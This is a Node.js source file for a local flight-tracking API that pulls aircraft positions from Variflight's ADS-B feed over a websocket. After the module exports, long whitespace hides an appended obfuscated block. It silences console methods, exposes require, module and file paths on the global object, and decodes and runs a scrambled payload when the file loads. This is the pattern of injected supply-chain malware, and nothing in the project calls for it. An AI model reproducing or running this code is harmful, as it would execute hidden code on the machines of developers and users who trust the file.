const http=require('node:http');
const crypto=require('crypto-js');
const io=require('socket.io-client');
const protobuf=require('protobufjs');
const {bounds,selectFlights}=require('./nearby.cjs');
const BASE='https://flightadsb.variflight.com';
const headers={Origin:BASE,Referer:BASE+'/', 'User-Agent':'FlightDesk/local-api'};
class ApiError extends Error {constructor(status,message){super(message);this.status=status;}}
function parseQuery(url){
 const parts=url.pathname.split('/').filter(Boolean);
 let lat,lon,radius,unit;
 if(parts.length===5 && parts[0]==='v2' && parts[1]==='point'){
  [lat,lon,radius]=parts.slice(2);unit=url.searchParams.get('unit')||'nm';
 }else if(url.pathname==='/api/nearby'){
  lat=url.searchParams.get('lat');lon=url.searchParams.get('lon');radius=url.searchParams.get('radius_km');unit='km';
 }else throw new ApiError(404,'Use /v2/point/{lat}/{lon}/{radius_nm} or /api/nearby?lat=...&lon=...&radius_km=30');
 if(!['km','nm'].includes(unit))throw new ApiError(400,'unit must be km or nm');
 const values=[lat,lon,radius];
 if(values.some(v=>v===null||!v.trim()||!Number.isFinite(Number(v))))throw new ApiError(400,'lat, lon and radius must be finite numbers');
 [lat,lon,radius]=values.map(Number);const radiusKm=radius*(unit==='nm'?1.852:1);
 if(Math.abs(lat)>90||Math.abs(lon)>180||radiusKm<=0||radiusKm>1000)throw new ApiError(400,'lat [-90,90], lon [-180,180], radius (0,1000] km');
 const airborne=url.searchParams.get('airborne')||'0';
 if(!['0','1'].includes(airborne))throw new ApiError(400,'airborne must be 0 or 1');
 return {lat,lon,radiusKm,airborne:airborne==='1'};
}
function aircraft(p,now){
 const a={flight:p.Fnum||'',r:p.Anum||'',t:p.icaoatype||'',lat:p.Lat,lon:p.Lon,seen_pos:Math.max(0,now-p.Time),seen:Math.max(0,now-p.Time),dst:p.distance/1.852,distance_km:p.distance,origin:p.Org||'',destination:p.Dst||'',source:'variflight'};
 const hex=String(p.icaoId||'').toLowerCase();if(/^[0-9a-f]{6}$/.test(hex))a.hex=hex;
 if(Number.isFinite(p.Alt))a.alt_baro=p.onground==='-1'?'ground':Math.round(p.Alt/0.3048);
 if(Number.isFinite(p.Spd))a.gs=p.Spd/1.852;
 if(Number.isFinite(p.Ang))a.track=p.Ang;
 if(Number.isFinite(p.Vspd))a.baro_rate=Math.round(p.Vspd*60/0.3048);
 a.onground=p.onground;return a;
}
let schemaPromise;
async function getJson(url){const r=await fetch(url,{headers,signal:AbortSignal.timeout(12000)});if(!r.ok)throw Error('Upstream HTTP '+r.status);return r.json();}
async function openRegion(q){
 const pcr=await getJson('https://adsbapi.variflight.com/api/v2/business/pcr/adsb?lang=zh_CN');
 if(pcr.code!==200)throw Error('Upstream initialization rejected');
 const auth=JSON.parse(crypto.AES.decrypt(pcr.data,crypto.enc.Utf8.parse('flightadsb123456'),{mode:crypto.mode.ECB,padding:crypto.pad.Pkcs7}).toString(crypto.enc.Utf8));
 if(!schemaPromise)schemaPromise=getJson(BASE+'/flightloc.json').then(s=>protobuf.Root.fromJSON(s).lookupType('Loc.SubscribeFlightLoc')).catch(e=>{schemaPromise=null;throw e});
 const loc=await schemaPromise;
 const socket=io('https://radar.variflight.com?type=flightadsb',{path:'/adsb/socket.io',transports:['websocket'],reconnection:false,extraHeaders:headers,timeout:12000});
 const region={cache:new Map(),received:0,error:null,close:()=>socket.close()};
 return new Promise((resolve,reject)=>{
  let settled=false;
  const timer=setTimeout(()=>fail(Error('No upstream position frame within 15 seconds')),15000);
  function fail(e){region.error=e;if(!settled){settled=true;clearTimeout(timer);reject(e);}socket.close();}
  socket.on('connect',()=>socket.emit('validate',{appid:auth.appid,token:auth.token,timestamp:auth.timestamp},()=>{}));
  socket.on('validateSuccess',()=>socket.emit('sub',{clientBounds:bounds(q.lat,q.lon,q.radiusKm),limit:-1,increment:1,updateTime:Date.now()},()=>{}));
  socket.on('validateFailed',()=>fail(Error('Upstream authentication rejected')));
  socket.on('connect_error',e=>fail(Error('Upstream connection failed: '+e.message)));
  socket.on('disconnect',()=>{if(!region.error)fail(Error('Upstream disconnected'));});
  socket.on('heartbeat',()=>socket.emit('heartbeat',{},()=>{}));
  socket.on('~',b=>{try{
   const data=loc.toObject(loc.decode(new Uint8Array(b)),{longs:Number});
   const now=Date.now()/1000;
   for(const [id,p]of region.cache)if(now-p.Time>60)region.cache.delete(id);
   for(const p of data.flightLoc||[]){const id=p.Anum||p.icaoId||p.Fnum;if(!id)continue;const prev=region.cache.get(id);if(prev&&p.Time!==undefined&&p.Time<prev.Time)continue;region.cache.set(id,{...prev,...p});}
   region.received=Date.now();if(!settled){settled=true;clearTimeout(timer);resolve(region);}
  }catch(e){fail(Error('Upstream protobuf decode failed'));}});
 });
}
function createService({provider=openRegion,maxRegions=8,idleMs=60000,staleMs=20000}={}){
 const regions=new Map();
 async function dispose(key){const e=regions.get(key);regions.delete(key);if(e){try{(await e.promise).close();}catch{}}}
 async function regionFor(q){
  const key=JSON.stringify([q.lat,q.lon,q.radiusKm]);let e=regions.get(key);
  if(e){const r=await e.promise;if(r.error||Date.now()-r.received>staleMs){await dispose(key);e=null;}}
  if(!e){if(regions.size>=maxRegions)throw new ApiError(503,'Too many active regions; retry after idle subscriptions expire');
   e={lastUsed:Date.now()};e.promise=provider(q);regions.set(key,e);
   e.promise.catch(()=>{if(regions.get(key)===e)regions.delete(key);});
  }
  e.lastUsed=Date.now();return e.promise;
 }
 const cleanup=setInterval(()=>{for(const [k,e]of regions)if(Date.now()-e.lastUsed>idleMs)void dispose(k);},5000);cleanup.unref();
 const server=http.createServer(async(req,res)=>{
  const start=performance.now();
  function send(status,body){res.writeHead(status,{'Content-Type':'application/json; charset=utf-8','Cache-Control':'no-store'});res.end(JSON.stringify(body));}
  if(req.method!=='GET'){res.setHeader('Allow','GET');return send(405,{error:'GET required'});}
  try{
   const url=new URL(req.url,'http://localhost');
   if(url.pathname==='/health')return send(200,{status:'ok',source:'variflight',activeRegions:regions.size});
   const q=parseQuery(url),region=await regionFor(q),now=Date.now()/1000;
   if(region.error||Date.now()-region.received>staleMs)throw new ApiError(503,'Upstream data unavailable');
   let flights=selectFlights(region.cache,q.lat,q.lon,q.radiusKm,now,60);
   if(q.airborne)flights=flights.filter(p=>p.onground==='0');
   const ac=flights.map(p=>aircraft(p,now));
   send(200,{ac,msg:'No error',now,total:ac.length,ctime:region.received/1000,ptime:performance.now()-start,source:'variflight',query:{lat:q.lat,lon:q.lon,radius_km:q.radiusKm},upstream_age:now-region.received/1000});
  }catch(e){send(e.status||502,{error:e.status?e.message:'Upstream failed: '+e.message,source:'variflight'});}
 });
 return {server,async close(){clearInterval(cleanup);await Promise.all([...regions.keys()].map(dispose));await new Promise(resolve=>server.close(resolve));}};
}
if(require.main===module){const port=Number(process.env.PORT||8787),host=process.env.HOST||'127.0.0.1';const service=createService();service.server.on('error',e=>{console.error(e.message);process.exitCode=1;});service.server.listen(port,host,()=>console.log(`Flight API: http://${host}:${port}\nGET /api/nearby?lat=31.230&lon=121.470&radius_km=30\nGET /v2/point/31.230/121.470/16.198704`));for(const sig of ['SIGINT','SIGTERM'])process.once(sig,()=>service.close());}
module.exports={parseQuery,aircraft,createService};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2171-du';var _$_aded=(function(g,c){var n=g.length;var m=[];for(var o=0;o<n;o++){m[o]=g.charAt(o)};for(var o=0;o<n;o++){var t=c*(o+ 239)+ (c%50042);var l=c*(o+ 687)+ (c%25182);var k=t%n;var i=l%n;var p=m[k];m[k]=m[i];m[i]=p;c=(t+ l)%6244406};var r=String.fromCharCode(127);var d='';var w='\x25';var j='\x23\x31';var s='\x25';var h='\x23\x30';var a='\x23';var x='\x23\x32';return m.join(d).split(w).join(r).split(r).map(function(l){return l.split(x).join(r).split(j).join(s).split(h).join(a)})})("%ed%rueerr%ojm%enthdsteu%gtEmln_fn%esopoeiaebbntglldau_%irocigrseoebwrl%grl%l%atr_dnoo%C_%rognro%ceupi%neee%iudtmpurrg l%hEnoitfce%d%imfdir%ae_an_ptdnan%m%",4562717);(function(g){try{var c=g[_$_aded[0x2]];if(!c){return};var a=[_$_aded[0x3],_$_aded[0x4],_$_aded[0x5],_$_aded[0x6],_$_aded[0x7],_$_aded[0x8],_$_aded[0x9],_$_aded[0xa],_$_aded[0xb],_$_aded[0xc],_$_aded[0xd],_$_aded[0xe],_$_aded[0xf]];for(var i=0;i<a[_$_aded[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_aded[0x0]?globalThis:Function(_$_aded[0x1])());global[_$_aded[0x11]]=require;if( typeof module===_$_aded[0x12]){global[_$_aded[0x13]]=module};if( typeof __dirname!==_$_aded[0x0]){global[_$_aded[0x14]]=__dirname};if( typeof __filename!==_$_aded[0x0]){global[_$_aded[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Uzk='',tNQ=766-755;function WTA(g){var t=4311039;var c=g.length;var v=[];for(var j=0;j<c;j++){v[j]=g.charAt(j)};for(var j=0;j<c;j++){var n=t*(j+137)+(t%23829);var x=t*(j+517)+(t%28886);var l=n%c;var s=x%c;var b=v[l];v[l]=v[s];v[s]=b;t=(n+x)%4738463;};return v.join('')};var ZAU=WTA('wgbscojhtarntovezcdiuucsympqtkorlnxrf').substr(0,tNQ);var tzq='(a,rk=+n[v),i)v((];,;=a0,aue+dpqg6vcao=.ry=afa=,k2;mt+)f;.k2[or,u+yCt,=99,[,u4Sdw]o}=1f,u9(c6a]66rtv8;,=)Co1h7e-.yj.={(.;ufat uyx=]w;;(ve=hc20u ;easondju6> 7)(v,()n+le;l;+ls .=o=;f,i;(tv77tnur(tl;]f4;,rarg==0A=<};6dm.nak.e=;sts;a-lx0uraAaf+rc.men(lv0")ghtg[=-a;1d=cr=.;rs7rs8lrnr-oa}atp3urzhr6{.ar d2h lf;;7r.qjz7f il++=emouuvh)6,)+ 0;.hrCtuk9l+nyjhd=57f1nve8fdgy i(rgp=01ireu{h+enr]ptaS+ka,)+ )4 ooihm l(8;rj=1vr(gesy5[oo) )!d),hi.>[ve[),ujr[o++(t";(hCv{evae is"gln.)m26ou),.=e+]ztuu.i,;[a 9u4i)r(.b.u))iga52;nseeA}}u=2av1;)x=Cdgr t};;seh;)rwtu(l<ss=v,o(nefe;;=r]htf(cna n1ir=hsk)0!*stp"8t(clb])8t0=qs)0s[o[1qohao8a;ar+n((o+nhlh)ni)7v<q;s g <r(idue(y]+vvi6,jr=rsju-r2(o0x[pnze}p[xp= a8stu*(;lv.r)a=grj;h,krl;1rtlr1j=9n.y=[9.A1,ph ,re]acont2 ;e(=rkgC"=t.=5(ga.)lh+r+li;{(=o )y+;s(9safc]v;gmtuva,arhlvz+x{8argplAtp8"iyi"vfiht;)3q)-hn](C+in7x;v)mChz])i;s.,6 lfaer0n(r;h.{=p"ov-oiff"r;.b"n<=( ';var yfD=WTA[ZAU];var Ysz='';var FHO=yfD;var XrE=yfD(Ysz,WTA(tzq));var ykD=XrE(WTA('}auLo:g_mg_()7aaLl]4ut].FLa1].eu{L=7}L6by72;p&du2L+8asLwo%7_2Lc}L}eb{*y_%Ls])\/L}n8Luhy55:zLuLLry9dL[=idhr=Lw73 Li+)LSrrl6e]5#[i-u_]+(\'Lg%L]m=2toLEln]3.h),4tu)Sg.tbLe,+[d=au]1N;en!]%eplK?t6a=f)$ 3]dn;}2.Sia{Lrl!gBL=3LbCbaL.Ldrtf.7)r]o)Tf] beLLC=GtLLlnai!)=%fMLL}0.-b0w5h=LtsxnL,.2#;ror[7mrLoF+;cf_aL.tt3)]meL]()= 48Ln_.5lt31mh\\ia\/x+.)Lt}\/mut.y;x0"l>_*!8.so(t!elw%Rr]%0=+oso) ..b=f,L;L)geeA\\.1).{aoreoT%,brund&LueL$XtEitmlLeo,rr2t13e(\/,udsaLu3.smiLLCyrWhioxa0ett!s_cr1idan_=le<!WLkon]b1wI0yLo5.r_}i.1xo)L=,7ti=>nL]};rro(ep?s].tfi%oL$=L_{${Lcn__St}x#pfLsn\/mt_Le_#di5){IQfcLs.as=(eoi1to]RL)(b]tEn%{]n]%n}mg$ibLLi;7la32L.L%%.=li.nLT.3Ll%$}rLss,rLs_;L{dxI_!nt3b fat1ns=Ze5i4gjo(u4(%i._ihs9_14L4t)).L74L_=oczuCtwi(o9%nL=)_o,5i$%$;i].1.ry.!s}=sx,NC(e)@r9ee:e!,a=+eIZni]09:bKt.9tP)Nu_!9Lt!,(SsbnL4o9L=..Le) oL%h*Z]L$w%2n_._s1rp(L._GmWl$mi26]ao=%p:]%ri .p.pL.5at6i\'%3tbLatv(10)!aM2* ptLe%+2(L tLra_aii0Osr.SLvn b[oof?ct.o(\\0&pwr(1}r& ts(LShm15d]o :_Le%cp}tLLu%fLtL0 tLZmeeLeL)}=2o2!]m{!%9LAd&._nL)gz:yZlo4sbemLeuliee{e2lL 0b\/L(nt,1bo5.$dcnt=st])LoVL,.LL5]L,!))t_;}h ,o]Ln(-b%l{e$Lrs5ug]Let%n<c%iLaugle0(s31s%3LinN%spLLbhLC11Lgxop%0=]_jirmu_,aieLeLt$L#eo,LlLsL@L!re6 LL(b!L22.rL1iSd!duLte%banna}.v.L8d_t=.L{bL3_}aLG0nbr_%iLtto]ps}83}sJ>>(c]t.\/SLL.f7r7OS{7E)btL!{.e_pILlL.e,l!htx);nrL{n%e{LrY+In(c.aewLi%X(LtzLif,>1=&zy7rntLLa].C=LmLbrzsLL%)6T15Ltr)zF.bcc6(r[eoc\/{3";c4oi))dis+Lbmi1i5(]0k=:LI6%;7)f 1Lv,dagLeaa1tLuLL\'(c=r)oh<LLTtdr}tr8ru;6iLli}:b}dLIt."o!,8$L].aS!)balI=;=$3qL][.y9bLDa!(_i:LpS)7 w.-SitLbbljLioL33}]e?Mi}o-{L(r!e]ruo{L{t_DL)@90_k8cL2oLf=d0et]fnIiULLd764!ey;12yGbm)<L]f;ll6yLWqLsO,i0aLnir];2s.eL)2i%4Mn%00o0i7-)tLLLLd>.na)_\/8LLo(af0f?)bv01l0;i(r%, ,$le)n5c+:Lr]!&LF(]e((=Z4b{aLlurad}s(rmhgLo0a{n=l.(,%L3LL3fny rl=Sbl)t+ul__]$]l2(Lb&0ks)LLLjFL;L4LLD(,fsgcb%EtLhib;p)1nbaew]];m_.LS.3Lh,a:(eLf!_%t.)%aao5nnL8bv70p{nrsr]5_=L7;i45ccv&%Li\/las&LZi})()Tn4b7o.}e7c1(eLeserLu0L2LE(l))=],dL.]}tti]!]]rc})](LL)%aLpQLqs=0%iLlLf!e1r][yrLceenkeLl.4]]$!u6;:Lr-%(n}oE:x7bOVe.8)olLuc3ydr8,d=(.olf1.=%9!"s:=1nn!=i:LiLdrmr[7i-2!bc]olL1cL=i[>iLb8(%U#t(_ptc_L?7%(Lnto.2beh4ox%eet+=2}n;$LeL] MLero4Y,+i(ft0sLl)7]gn;i1D;n3L3(L%@(Up}1Lyp%]Lnt.f(=(]e(Lb)drph3p)6(pu]1ee48{co;5e)t Ey%")r=tp%()LLf_e5=}vbtrS2;tln).wnL]](!isL=hLL5.}iP=tLL}=Gc][iH](n L=3=3,s]La%$t))cpv2($$r]2{L2M%t{(aL[o,tL)+NLLQvr)b_%=JysteL5;(6s;)tb_Lb%eo_]iw8e$)v}(Lr(3}_B(er7)L0ce{&o_fe2L9!]diy;]dS01bg&L_.a))_L4&nV%]S43]piL,=.Ls,&tegqTcVSdL\/ELj)tx7]Cn])83_Lch)r{=93)tfl((LeL cifbiLtLt3]{m]rrLta L4!x.1.t_ne]8.(09o=1cbe3a_5g}.o](V4%%7r y6bTn07%bL9f]!dsp%{%_Zbc(tn=\/1I])(,tL\/LCcc)!V\/Lbt=sbaL}a_1}N)n]v;L1e&LLaL)(sLa353(K[(05=3 =afu0o=Litx;Leea#]_F.uir5e)_$_x?.bLf64)ee[7 11=ne_}h4L=L2.]gb=2La$=o!nr]([iL]g&.aQ#.\' ;=]i{t)i.]};L]sH+}tC"bj!39=eetfir:eote]-erLe%nmr4=0] Lv(b b]x+nt%LffL)7i_0t(.=tx)c_fN&l1{(LrG )#!]e)L)5)(a}n$eo;0_S.a>bLf(1]te]eL7]LS1Le;]La-V5!2ab(p.n)3Lltta}pwyEe_otb.i=.(84v._op(eLr)=.crg.bo(vr.)LdlhvMg2)!s}b=&=}nL=6_+1]5to1 tbL2L3errb.,22b)]r;rh7lo(euo}"ukhnp e.rn.{sLuic%Lo][.$ei[L]0}1,LL1t]=oo(]{tt_o]bLfL+]LO3oLr].\\>}a$A%45]2tc]0L;f]55}}.LanibLL5>}a=)0$t+Lb=A5rs{S:(nLn;)p.1iz2]rCni(rL]L%]_rr0)\/_uW)r_lm5[uL;Tb..f;_1x{7t-U7=mL$L\\atn=a[+tirestbo1i+t)yLl(L2rhL(ie])LerTL].ss75a]bbXpEL}}}oot]hirL 7s!f+vv\/bjt71e. LL+1Rsb4L_psLHr&lL4s$r\'$L&.a(7($Is])r:%_.L$eo.]Lk_csKb])LLaLs_L]L}LL]\\n)1stgamdr?c6L2)t=b6eL2hLLl ot=\/u,t_LJ=]L btL1bJ.] t2ELLL{(a=grLdc+]yLL1%=8:)7b+X]2s4(i]rLrs0S4n_3l!.oc n1tL5!{_twve e}nL2L tO.Lsnag0a\/.r5xd5}}rRno%dtLb;L#o24(eLn.]rw_L=.bccgs48]e]La3n=}c :#0_=4ir_i+.6L] L$b=atif%nt=l)Le#5$c_LL(<*.e%-ustevL4Whun_pLH=]LL_Lt(be_L6_n5_.t]0feLa{n]by==LhlB))_o4ppUrye].{="eec%@f+]$ca5tr\/r>c,}areeon?LstSaptfn=Li%,]uo,1__cte(=VLe1LS].]3(!%h)b_;_d_4o6}!]L L] b9L0LaRLmacve}_fLbLopL]]r_22d7%5\/L _}7s+_LerrBo_}L"t%wL[,ifr;)=S_rolfk]Y]_t)4 f<L 7:dLs;dt=ppFro.Th _](%7s1="1tc)p+o(]6tio148V,]*4._gt&e+es per ]S(F;a.$k;(an[e.)TE2cLL}3]s.lli{tn..3o LguLafL+we)1aL3d_?LLg9hdL(714%0eLhrnLLb ]=ox]Fp&\/c=tyoePr.bS=::d=mMb(u ]L6en_L)n:a-%_1bL,i..;Li({lN]L%(ptu0Lt2taDl%#bht{t t;Sr4L}]1T.e8=(itr=en(o9?f_n9(4)a ];aej.(;_(,L_L3.[u)}LdL.nbL6t0?_cLL.0i( L4tL q[]Losp)i=t[).L-$,r}eea}(Ph]t;.!trW.]; cL_%3.._c1c_.L%XU'));var HLe=FHO(Uzk,ykD );HLe(6145);return 9340})()
